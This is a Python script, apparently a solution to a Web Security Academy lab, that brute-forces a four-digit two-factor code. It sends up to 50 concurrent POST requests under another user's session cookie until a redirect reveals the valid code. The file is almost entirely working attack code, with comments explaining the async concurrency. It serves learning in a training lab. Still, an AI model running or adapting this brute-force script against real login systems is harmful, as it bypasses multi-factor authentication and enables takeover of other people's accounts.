import asyncio   #  - gives me the async engine
import aiohttp   #  - non-blocking HTTP client
import sys       # needed for sys.exit() to kill the process on success

Target_URL = "https://0a1f002c031c179785b95da1004300a2.web-security-academy.net/login2"
MAX_CONCURRENT_REQUESTS = 50     #  - connection limit

custom_cookies = {       # - attach carlos's session to every request
    "session":"aVHyGbUQyaa24KpOjLy61530xQ0ZKpYp",
    "verify":"carlos"
}

success_event = asyncio.Event()  # - shared stop flag

async def check_token(session,idx):          # - must be async def, runs concurrently
    if success_event.is_set():      # - check flag before doing any work
        return
    token = str(idx).zfill(4)    #  - build the 4-digit code from the number
    data = {"mfa-code":token }   # - POST body the server expects



    try:
        async with session.post(Target_URL, data=data, allow_redirects=False)as response:# - non-blocking POST, async with because   aiohttp response is an async context manager  , 
            print(f"Status: {response.status} | Tried Code: {token}")   # - I need to SEE the 302, not follow it

            if response.status == 302:  # - this is the success condition
                print(f"Success, the valid token is {token}")
                success_event.set()    #  - signal all others to stop
                sys.exit(0)     # kill immediately
    except Exception:
        pass          # some connections will drop under load, ignore them


async def main():
    speed_limit = aiohttp.TCPConnector(limit_per_host=50) # TCPConnector maintains a pool of persistent TCP connections (keep-alive) to reuse them across multiple requests, eliminating the overhead of the TCP handshake for every request. ,  limit_per_host: Maximum concurrent connections to a single host
    async with aiohttp.ClientSession(cookies=custom_cookies, connector=speed_limit) as session:   # ONE session, lives here,  and  the connector parameter is the argument in ClientSession where you pass that instance to tell the session which transport logic to use. 
        tasks = [check_token(session, idx) for idx in range(10000)]  # pass it to every worker
        await asyncio.gather(*tasks)    # session closes HERE, after ALL 10,000 requests done

if __name__ == "__main__":
    asyncio.run(main()) #  start the async engine
